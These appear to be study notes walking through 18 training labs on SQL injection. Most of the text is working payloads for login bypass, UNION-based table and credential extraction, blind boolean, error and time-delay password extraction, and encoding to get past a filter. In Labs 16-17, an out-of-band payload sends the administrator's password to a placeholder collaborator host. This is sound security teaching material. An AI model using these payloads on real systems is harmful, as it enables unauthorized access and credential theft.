# Lab 1: SQL injection vulnerability in WHERE clause allowing retrieval of hidden data

The application executes the following query to filter released products:

`SELECT * FROM products WHERE category = 'Gifts' AND released = 1`

By injecting the payload `' OR 1=1--`, the query becomes:

`SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1`

**Mechanism**

- the `*` operator selects all columns from the database
- the injected `OR 1=1` condition is always true, which bypasses the category filter
- the `--` sequence comments out the remainder of the query, removing the `AND released = 1` restriction

The application displays all the products.

# Lab 2: SQL injection vulnerability allowing login bypass

The application executes the following query:

`SELECT * FROM users WHERE username='username' and password='password'`

By injecting the payload `administrator'--`, the query becomes:

`SELECT * FROM users WHERE username='administrator'--' and password='password'`

**Mechanism**

- `'` closes the string for the username
- `--` comments out the rest of the query, bypassing the password check

# Lab 3: SQL injection attack, querying the database type and version on Oracle

- determine the column count using the DUAL table: `' UNION SELECT 'abc', 'def' FROM dual--` (Oracle requires a `FROM` clause in every `SELECT` statement; the built-in `dual` table can be used for this)
  - *Oracle's DUAL table has a column named DUMMY and a single row holding the value `X`. When executing `SELECT 'x', 'y' FROM dual`, the database evaluates `x` and `y` for its single row, returning two columns instead of the DUMMY column*
- retrieve the database version: `' UNION SELECT banner, null FROM v$version--`

# Lab 4: SQL injection attack, querying the database type and version on MySQL and Microsoft

- determine the column count: `' UNION SELECT 'abc', 'def'#` or `' UNION SELECT NULL, NULL-- a` *(MySQL requires a space after the trailing `--`)*
- retrieve the database version: `' UNION SELECT @@version, null#`

# Lab 5: SQL injection attack, listing the database contents on non-Oracle databases

- determine the column count: `' ORDER BY 3--` or `' UNION SELECT NULL, NULL--`
- determine the column data type: `' UNION SELECT 'x', 'y'--`
- retrieve the table name: `' UNION SELECT table_name, NULL FROM information_schema.tables--`
- retrieve the column name: `' UNION SELECT column_name, NULL FROM information_schema.columns WHERE table_name='users_kertzz'--`
- exfiltrate credentials from the target table: `' UNION SELECT username_jakhwp, password_ekqzmp FROM users_kertzz--`

# Lab 6: SQL injection attack, listing the database contents on Oracle

- determine the column data type: `' UNION SELECT 'x', 'y' FROM dual--`
- retrieve the table name: `' UNION SELECT table_name, NULL FROM all_tables--`
- retrieve the column name: `' UNION SELECT column_name, NULL FROM all_tab_columns WHERE table_name='USERS_PVVXMU'--`
- retrieve credentials from the target table: `' UNION SELECT USERNAME_SQXIRA, PASSWORD_LPJJBN FROM USERS_PVVXMU--`

# Lab 7: SQL injection UNION attack, determining the number of columns returned by the query

- determine the column count: `' UNION SELECT NULL, NULL, NULL--` or `' ORDER BY 3--` (add more `NULL` values, or increase the `ORDER BY` index, until the error message disappears)

*We can also use the `ORDER BY` clause to find the column count — we don't need to specify the column name, we can use the column index.*

*We use `NULL` values to determine the column count because `NULL` is compatible with any data type, such as string or int.*

# Lab 8: SQL injection UNION attack, finding a column containing text

- determine the column count: `' UNION SELECT NULL, NULL, NULL--`
- determine which column can hold strings: `' UNION SELECT NULL, 'anhh8N', NULL--`

# Lab 9: SQL injection UNION attack, retrieving data from other tables

- determine the column count: `' UNION SELECT NULL, NULL--`
- determine which columns can hold strings: `' UNION SELECT 'x', 'y'--`
- retrieve credentials from the target table: `' UNION SELECT username, password FROM users--`

# Lab 10: SQL injection UNION attack, retrieving multiple values in a single column

- determine the column count: `' UNION SELECT NULL, NULL--`
- determine which columns can hold strings:
  - `' UNION SELECT 'str', NULL--` -> error
  - `' UNION SELECT NULL, 'str'--` -> 200 OK
- retrieve credentials through one column using concatenation: `' UNION SELECT NULL, username || '~' || password FROM users--`

# Lab 11: Blind SQL injection with conditional responses

- detect the difference in behavior:
  - `' AND 1=1--` or ``' AND '1'='1`` -> 200 OK, the conditional is true, the "Welcome back!" message appears
  - `' AND '1'='2` -> 200 OK, but the conditional is false, the "Welcome back!" message disappears
- confirm the `users` table exists: `' AND (SELECT 'a' FROM users LIMIT 1)='a` *(we need `LIMIT 1` — without it, the subquery returns multiple rows and causes an error, breaking the query)*
- confirm the administrator user exists: `' AND (SELECT 'a' FROM users WHERE username='administrator')='a` -> receives the "Welcome back!" message, confirming the administrator exists
- determine the password length: `' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a`
- extract one character at a time until we get the full password: `' AND (SELECT SUBSTRING(password, 1, 1) FROM users WHERE username='administrator')='a`

# Lab 12: Blind SQL injection with conditional errors

- detect the difference in behavior:
  - `'` -> 500 Internal Server Error
  - `''` -> 200 OK
- determine the database type:
  - `' || (SELECT '') ||'` -> 500 Internal Server Error (a bare `SELECT` without `FROM` fails — suggesting this isn't a database that allows that syntax)
  - `' || (SELECT '' FROM dual) ||'` -> 200 OK — this is Oracle
  - `' || (SELECT '' FROM nondb) ||'` -> confirms again (a nonexistent table still returns an error, as expected)
- confirm the `users` table exists: `' || (SELECT '' FROM users WHERE ROWNUM=1) || '` *(we need `ROWNUM = 1` — without it, the database returns multiple rows and causes an error)*
- test that a conditional can cause the error:
  - `' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '` -> causes the 500 Internal Server Error
  - `' || (SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '` -> the 500 error disappears
- confirm the administrator user exists:
  - `' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '`
  - `' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administratorzzz') || '`
  - *the database checks the `users` table first, then evaluates the `WHERE` condition, and only then executes the `SELECT`. If the table doesn't exist, or exists but the condition isn't satisfied, the `SELECT` never executes*
- check the password length: `' || (SELECT CASE WHEN LENGTH(password)>1 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') ||'` -> the 500 error appears
- extract one character at a time until we get the full password: `' || (SELECT CASE WHEN SUBSTR(password, 1, 1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '`

# Lab 13: Visible error-based SQL injection

- entry point detection: `'` -> `Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = 'bc7jgBLHtrOoeEZt''. Expected char` — the application discloses the full query
- adding a `--` comments out the rest of the query: `'--` -> the error message disappears
- test a subquery:
  - `' AND CAST((SELECT 1) AS int)--` -> `ERROR: argument of AND must be type boolean, not type integer Position: 63` (because `AND` requires a boolean condition)
  - `' AND CAST((SELECT 1) AS int)=1--` -> the error message disappears
  - `' AND CAST((SELECT username FROM users) AS int)=1--` -> `Unterminated string literal started at position 95 in SQL SELECT * FROM tracking WHERE id = 'bc7jgBLHtrOoeEZt' AND CAST((SELECT username FROM users) AS i'. Expected char` — the query is truncated
- (unclear label in the original notes — "Delete trackingId"): `' AND CAST((SELECT username FROM users) AS int)=1--` -> `ERROR: more than one row returned by a subquery used as an expression`
- add `LIMIT 1`: `' AND CAST((SELECT username FROM users LIMIT 1) AS int)=1--` -> `ERROR: invalid input syntax for type integer: "administrator"`
- extract the password: `' AND CAST((SELECT password FROM users LIMIT 1) AS int)=1--` -> `ERROR: invalid input syntax for type integer: "5tovmnp042opw57qf23b"` — this discloses the administrator's password

# Lab 14: Blind SQL injection with time delays

- test the time delay: `'||pg_sleep(10)--` — the application sleeps for 10 seconds

# Lab 15: Blind SQL injection with time delays and information retrieval

- test a subquery that causes a time delay:
  - `' ; SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--` — `1=1` is always true, so the application sleeps 10 seconds
  - `' ; SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--` — no delay
- confirm the administrator exists: `' ; SELECT CASE WHEN (username='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--` — the application sleeps 10 seconds, confirming the administrator exists
- check the password length: `' ; SELECT CASE WHEN (username='administrator' AND LENGTH(password) > 1) THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--`
- extract one character at a time until we get the full password: `' ; SELECT CASE WHEN (username='administrator' AND SUBSTRING(password, 1, 1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--`

# Lab 16: Blind SQL injection with out-of-band interaction

- test an out-of-band network connection:

  ``'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--``

*The application processes queries via two different channels. The first channel handles direct user input synchronously, such as a product search. The second channel processes the TrackingId asynchronously, providing no response. Because the second channel is completely blind, we use out-of-band techniques to exfiltrate data.*

# Lab 17: Blind SQL injection with out-of-band data exfiltration

- extract credentials from the target table via out-of-band network connection:

  ``'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--``

# Lab 18: SQL injection with filter bypass via XML encoding

- entry point detection: `+1` — the expression `1 + 1` evaluates to a different product ID
- determine the column count: `UNION SELECT NULL` — the WAF blocks this payload with the response "Attack detected"
- use the Hackvertor extension to encode the payload: `Extensions > Hackvertor > Encode > dec_entities/hex_entities`
  - `<@hex_entities>1 UNION SELECT NULL</@hex_entities>` — retrieves the NULL values
- use concatenation to extract credentials in a single row: `<@hex_entities>1 UNION SELECT username || '~' || password FROM users</@hex_entities>`

*While we typically manipulate query strings to execute SQLi attacks, in some cases applications accept input in JSON or XML formats. If this input is user-controllable, it can also be used to perform a SQLi attack.*
